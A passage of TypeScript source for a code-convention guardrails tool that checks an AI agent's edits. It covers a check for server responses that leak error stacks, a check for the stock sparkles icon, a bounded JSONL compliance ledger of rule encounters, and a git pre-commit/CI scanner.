    const leak = new RegExp(`${id}\\??\\.(?:message|stack|meta)\\b|\\b(?:String|JSON\\.stringify)\\(\\s*(?:${alt})\\s*\\)|\\$\\{\\s*(?:${alt})\\s*\\}|${id}\\.toString\\(`);
    const rawObject = new RegExp(`[{,:]\\s*(?:${alt})\\s*[,}]|^\\s*(?:${alt})\\s*$`);
    const stackOnly = new RegExp(`${id}\\??\\.stack\\b`);
    const lines = content.split("\n");
    const out = new Map<number, LineHit>();
    // Each line of the body, clipped to the call, is tested on its own so the finding lands on
    // the line that leaks and a `^...$` anchor means the whole of that line's share of the body.
    const judge = (from: number, to: number, re: RegExp, raw?: RegExp): void => {
        const outer = raw ? topLevelText(content, from, to) : "";
        const body = topLevelText(content, from, to, true);
        let at = from;
        for (let i = lineOfOffset(content, from) - 1; at < to; i++) {
            const eol = content.indexOf("\n", at);
            const end = eol === -1 || eol > to ? to : eol;
            const hit = re.test(body.slice(at - from, end - from)) || (raw !== undefined && raw.test(outer.slice(at - from, end - from)));
            at = end + 1;
            if (!hit || COMMENT_LINE.test(lines[i]!) || allowedAt(lines, i, ALLOW_INTERNAL_ERROR)) continue;
            out.set(i + 1, { line: i + 1, detail: lines[i]!.trim().slice(0, 120) });
        }
    };
    for (const m of content.matchAll(STATUS_THEN_BODY)) {
        if (!SERVER_ERROR_STATUS.test(m[1]!)) continue;
        const call = spawnArguments(content, m.index! + m[0].length - 1);
        if (call) judge(m.index! + m[0].length, call.close, leak, rawObject);
    }
    for (const m of content.matchAll(BODY_THEN_STATUS)) {
        const call = spawnArguments(content, m.index! + m[0].length - 1);
        if (!call || call.args.length < 2) continue;
        if (!call.args.slice(1).some((a) => SERVER_ERROR_STATUS.test(content.slice(a.from, a.to)))) continue;
        judge(call.args[0]!.from, call.args[0]!.to, leak, rawObject);
    }
    for (const m of content.matchAll(PLAIN_BODY)) {
        const call = spawnArguments(content, m.index! + m[0].length - 1);
        if (call) judge(m.index! + m[0].length, call.close, stackOnly);
    }
    return [...out.values()].sort((a, b) => a.line - b.line);
}

// A3: the sparkles glyph.
/** Icon packages whose sparkles glyph is the stock "AI" icon, and the names it is exported under. */
const SPARKLES_IMPORT = /\bimport\s+(?:type\s+)?\{([^}]*)\}\s*from\s*["']((?:@lucide\/|lucide-)[\w/-]+|@heroicons\/[\w/-]+|@tabler\/icons-[\w-]+|@phosphor-icons\/[\w/-]+)["']/g;
const SPARKLES_NAME = /^(?:Sparkles|SparklesIcon|LucideSparkles|IconSparkles|Sparkle|SparkleIcon)$/;
const ALLOW_SPARKLES = /enigma:allow-sparkles-icon/;

/** The sparkles glyph imported from an icon package: the stock "this is AI / this is new" icon. */
export function sparklesIcon(content: string): LineHit[] {
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (const m of content.matchAll(SPARKLES_IMPORT)) {
        const name = m[1]!.split(",").map((s) => s.trim().split(/\s+as\s+/)[0]!.trim()).find((s) => SPARKLES_NAME.test(s));
        if (!name) continue;
        const at = m.index! + m[0].indexOf(name);
        const i = lineOfOffset(content, at) - 1;
        if (COMMENT_LINE.test(lines[i]!) || allowedAt(lines, i, ALLOW_SPARKLES) || allowedAt(lines, lineOfOffset(content, m.index!) - 1, ALLOW_SPARKLES)) continue;
        out.push({ line: i + 1, detail: `${name} from ${m[2]}` });
    }
    return out;
}
// --- compliance ledger ----------------------------------------------------------------
//
// WHY IT EXISTS: a rule that is skipped leaves no trace. A block is fed back and then forgotten,
// a warn exits 0 and is never seen at all, and an auto-fix is silent by design - so "the agent
// keeps ignoring this convention" has never been answerable with anything but a memory of it.
// The ledger is the measurement channel: one line per finding the model was actually confronted
// with, which turns "it skips optimistic UI" into a count per rule, and tells a rule that fires
// constantly (a candidate for a fixer, or for being wrong) from one that never fires at all.
//
// Deliberately only the MODEL-FACING channels write here - the post-edit hook and the turn-end
// sweep. The commit backstop re-scans whole files, so recording there would bury the signal under
// a repository's pre-existing code, which is exactly what this is meant to measure the absence of.

/** What happened to a finding: repaired by code, blocked the agent, or only advised it. */
export type Outcome = "fixed" | "blocked" | "warned";

/** One recorded encounter between the agent and a rule. */
export interface LedgerEntry {
    at: string;
    rule: string;
    severity: Severity;
    outcome: Outcome;
    stage: LedgerStage;
    file: string;
    line?: number;
}

/**
 * Keep the ledger bounded: past this size the oldest entries are dropped.
 *
 * The two populations get SEPARATE quotas because they arrive at wildly different rates, and one
 * budget let the fast one evict the slow one. Convention rows are deduplicated per day (roughly one
 * per rule per day), so 2000 of them is months of the compliance history `enigma guardrails stats`
 * was built to report. Reply rows are deliberately per turn and never deduplicated, so a chatty
 * session produces them by the hundred - under a shared budget they would push the conventions out
 * of the file within days. Their own question ("is the agent still padding replies") is a
 * short-window one, so a small reserve answers it without spending the long-window one.
 */
const LEDGER_MAX_BYTES = 512 * 1024;
const LEDGER_KEEP = 2000;
const LEDGER_KEEP_REPLY = 200;

/** Where the ledger lives. ENIGMA_GUARDRAILS_LOG relocates it (required by the tests, which must never write to the real one). */
function ledgerPath(): string {
    return process.env.ENIGMA_GUARDRAILS_LOG || join(homedir(), ".enigma", "guardrail-log.jsonl");
}

/** One encounter's identity, ignoring when it happened: the same violation, seen again. */
function ledgerKey(rule: string, outcome: Outcome, file: string, line?: number): string {
    // JSON rather than a joined string: a path may contain whatever separator was picked, and two
    // different findings colliding on one key would drop a real encounter from the count.
    return JSON.stringify([rule, outcome, file, line ?? null]);
}

/**
 * Encounters already recorded TODAY, as identity keys. The turn-end sweep re-reads the whole branch
 * diff every turn, so an unfixed violation is found again on every later turn - including the
 * conversational ones that produced no code. Appending each of those would turn one violation into
 * dozens of rows, all of them in the "the agent got away with it" column, which is the single number
 * this ledger exists to report.
 */
function recordedToday(day: string): Set<string> {
    const seen = new Set<string>();
    eachLedgerEntry(1, (e) => { if (e.at.slice(0, 10) === day) seen.add(ledgerKey(e.rule, e.outcome, e.file, e.line)); });
    return seen;
}

/**
 * Append findings to the ledger. Best-effort in every failure mode: a read-only home, a missing
 * directory or a corrupt file must never turn a convention check into a broken edit, so nothing
 * here throws and nothing here blocks.
 *
 * THAT GUARANTEE IS TOTAL AND IT LIVES HERE, not at the call sites. The whole body is inside the
 * catch, not only the file IO: resolving the day, reading the dedupe set and resolving the path all
 * run before a byte is written and every one of them can fail. It was guarded per use before, which
 * is not a guarantee but a review item - the turn-end hook wrapped one of its two call sites and
 * left the other bare, and a throw from that one escaped `runVerifyHook` entirely, so the caller's
 * `process.exit(runVerifyHook(payload))` was never reached, Node left with 1, and a Stop hook that
 * had decided to block silently did not. No caller needs a guard; a new one cannot forget it.
 *
 * Deduplicated per day EXCEPT for an edit-stage block and the reply stage. The edit-stage block is
 * the only case where a repeat is a genuinely new encounter: the hook exited 2, the model was
 * stopped and answered it, so seeing the same rule again means it wrote the violation again.
 * Everything else is the same violation seen twice. The edit hook re-scans the WHOLE file on every
 * write, so without this an agent touching one line of a legacy route file appends a row per
 * pre-existing violation, on every edit of that file - inflating precisely the "the agent got away
 * with it" column with code the agent never wrote, which is the one number this ledger exists to
 * report.
 *
 * The reply stage skips it for the same reason turned the other way: a reply is written fresh every
 * turn, so the same rule seen twice is two encounters and not one violation counted twice - which
 * is the whole point of recording the style findings that are not allowed to block. Deduplicating
 * there would erase the count, and it would pay for it: `recordedToday` reads and parses the entire
 * ledger, on the Stop hook, whose cost model is one regex sweep over one string, and it would grow
 * with the file these rows are themselves filling.
 */
export function recordFindings(findings: Finding[], outcome: Outcome, stage: LedgerStage = "edit"): void {
    if (!findings.length) return;
    try {
        const at = new Date().toISOString();
        const dedupe = stage !== "reply" && !(stage === "edit" && outcome === "blocked");
        const seen = dedupe ? recordedToday(at.slice(0, 10)) : null;
        const rows: string[] = [];
        for (const f of findings) {
            if (seen) {
                const key = ledgerKey(f.ruleId, outcome, f.file, f.line);
                if (seen.has(key)) continue;
                seen.add(key);
            }
            rows.push(JSON.stringify({ at, rule: f.ruleId, severity: f.severity, outcome, stage, file: f.file, line: f.line } satisfies LedgerEntry));
        }
        if (!rows.length) return;
        const path = ledgerPath();
        mkdirSync(dirname(path), { recursive: true });
        let size = 0;
        try { size = statSync(path).size; } catch { /* first write */ }
        if (size > LEDGER_MAX_BYTES) {
            const kept = rotateLedger(readFileSync(path, "utf8"));
            writeFileSync(path, kept.length ? `${kept.join("\n")}\n` : "");
        }
        appendFileSync(path, `${rows.join("\n")}\n`);
    } catch { /* the ledger is a measurement, never a gate */ }
}

/**
 * The lines that survive rotation, oldest first: the newest LEDGER_KEEP convention rows and the
 * newest LEDGER_KEEP_REPLY reply rows, each counted against its own quota so the fast population
 * cannot evict the slow one. A line too corrupt to classify ages out with the conventions - it came
 * from the same appends and there is nothing else to charge it to.
 */
function rotateLedger(text: string): string[] {
    const lines = text.split("\n").filter(Boolean);
    const kept: string[] = [];
    let conventions = 0;
    let replies = 0;
    for (let i = lines.length - 1; i >= 0; i--) {
        const line = lines[i]!;
        let reply = false;
        try { reply = (JSON.parse(line) as LedgerEntry)?.stage === "reply"; } catch { /* unclassifiable: a convention row */ }
        if (reply) {
            if (replies >= LEDGER_KEEP_REPLY) continue;
            replies++;
        } else {
            if (conventions >= LEDGER_KEEP) continue;
            conventions++;
        }
        kept.push(line);
    }
    return kept.reverse();
}

/**
 * Visit every readable entry newer than `sinceDays` (0 = all), oldest first. The one reader behind
 * readLedger, countLedger and the dedupe, so a caller that only needs a count never allocates the
 * whole array - the dashboard status endpoint asks for one on every request.
 */
function eachLedgerEntry(sinceDays: number, visit: (entry: LedgerEntry) => void): void {
    let text: string;
    try { text = readFileSync(ledgerPath(), "utf8"); } catch { return; }
    const cutoff = sinceDays > 0 ? Date.now() - sinceDays * 86_400_000 : 0;
    for (const line of text.split("\n")) {
        if (!line.trim()) continue;
        try {
            const entry = JSON.parse(line) as LedgerEntry;
            if (typeof entry?.rule !== "string") continue;
            if (cutoff && Date.parse(entry.at) < cutoff) continue;
            visit(entry);
        } catch { /* a truncated write is one lost line, not a broken report */ }
    }
}

/**
 * Is this row a CONVENTION encounter - a rule broken in the code the agent produced?
 *
 * The reply-prose rows of the output-style gate share this file but answer a different question,
 * and both readers below are the convention ones: `enigma guardrails stats` reports which
 * conventions the agent keeps breaking, and the dashboard's guardrails number counts rule
 * violations. A padded reply is neither, and it arrives once per turn, so counting it there would
 * swamp the number it was mixed into. Reply rows are read through readReplyLedger instead.
 */
function isConvention(entry: LedgerEntry): boolean {
    return entry.stage !== "reply";
}

/** Read the convention ledger, newest last. A malformed line is skipped rather than failing the read. */
export function readLedger(sinceDays = 0): LedgerEntry[] {
    const out: LedgerEntry[] = [];
    eachLedgerEntry(sinceDays, (entry) => { if (isConvention(entry)) out.push(entry); });
    return out;
}

/** The other half of the same file: what the turn-end style gate found in the agent's replies. */
export function readReplyLedger(sinceDays = 0): LedgerEntry[] {
    const out: LedgerEntry[] = [];
    eachLedgerEntry(sinceDays, (entry) => { if (!isConvention(entry)) out.push(entry); });
    return out;
}

/** How many convention findings were recorded in the window, without building the entry list for them. */
export function countLedger(sinceDays = 0): number {
    let count = 0;
    eachLedgerEntry(sinceDays, (entry) => { if (isConvention(entry)) count++; });
    return count;
}

/** Per-rule totals, most-violated first - the answer to "which convention does the agent keep skipping". */
export function summarizeLedger(entries: LedgerEntry[]): { rule: string; total: number; blocked: number; warned: number; fixed: number; last: string; }[] {
    const by = new Map<string, { rule: string; total: number; blocked: number; warned: number; fixed: number; last: string; }>();
    for (const e of entries) {
        const row = by.get(e.rule) || { rule: e.rule, total: 0, blocked: 0, warned: 0, fixed: 0, last: e.at };
        row.total++;
        if (e.outcome === "blocked") row.blocked++;
        else if (e.outcome === "warned") row.warned++;
        else row.fixed++;
        if (e.at > row.last) row.last = e.at;
        by.set(e.rule, row);
    }
    return [...by.values()].sort((a, b) => b.total - a.total || a.rule.localeCompare(b.rule));
}

// --- standalone commit/CI backstop -------------------------------------------------

function gitFiles(all: boolean): string[] {
    const out = execFileSync("git", all ? ["ls-files"] : ["diff", "--cached", "--name-only", "--diff-filter=ACM"], { encoding: "utf8", windowsHide: true });
    return out.split("\n").map((s) => s.trim()).filter(Boolean);
}

export interface ScanResult { ok: boolean; blocks: Finding[]; warns: Finding[]; count: number; notRepo?: boolean; }

/** Scan staged (default) or all tracked files. Full-file scan, matching guard.ts (no changed-line intersection). */
export function runGuardrailsScan(all: boolean): ScanResult {
    let files: string[];
    try { files = gitFiles(all); }
    catch { return { ok: true, blocks: [], warns: [], count: 0, notRepo: true }; }
    const root = process.cwd();
    const blocks: Finding[] = [];
    const warns: Finding[] = [];
    for (const file of files) {
        let content: string;
        try { content = readFileSync(file, "utf8"); } catch { continue; }
        if (content.includes("\0")) continue;
        for (const f of checkFile(file, content, root)) (f.severity === "block" ? blocks : warns).push(f);
    }
    return { ok: blocks.length === 0, blocks, warns, count: files.length };
}

/** CLI entry for the standalone backstop: print results, return the exit code. */
export function runGuardrailsScanCli(all: boolean): number {
    const r = runGuardrailsScan(all);
    if (r.notRepo) { console.error("enigma-guardrails: not a git repository; nothing to check."); return 0; }
    if (r.warns.length) {
        console.error(`enigma-guardrails: ${r.warns.length} suggestion(s):`);
        for (const w of r.warns) console.error(`  ! ${formatFindings([w])}`);
    }
    if (r.blocks.length) {
        console.error(`\nenigma-guardrails: BLOCKED - ${r.blocks.length} convention violation(s):`);
        for (const b of r.blocks) console.error(`  x ${formatFindings([b])}`);
        console.error("\nTo bypass intentionally for one commit: git commit --no-verify");
        return 1;
    }
    console.log(`enigma-guardrails: ${r.count} ${all ? "tracked" : "staged"} file(s) checked, no blocking violations.`);
    return 0;
}

// Run standalone only when this file is itself the program entry (the built
// dist/guardrails.js, the copied .githooks/guardrails.mjs, or src/guardrails.ts via
// tsx). The basename guard is required because this module is also bundled into the CLI
// (cli.ts imports runGuardrailsHook); there import.meta.url and argv[1] both resolve to
// enigma.js, so a bare equality check would mis-fire on every command.
const grEntry = process.argv[1] ?? "";
const isGrEntry = /(^|[\\/])guardrails\.[mc]?[jt]s$/.test(grEntry);
if (isGrEntry && fileURLToPath(import.meta.url) === grEntry) {
    process.exit(runGuardrailsScanCli(process.argv.includes("--all")));
}
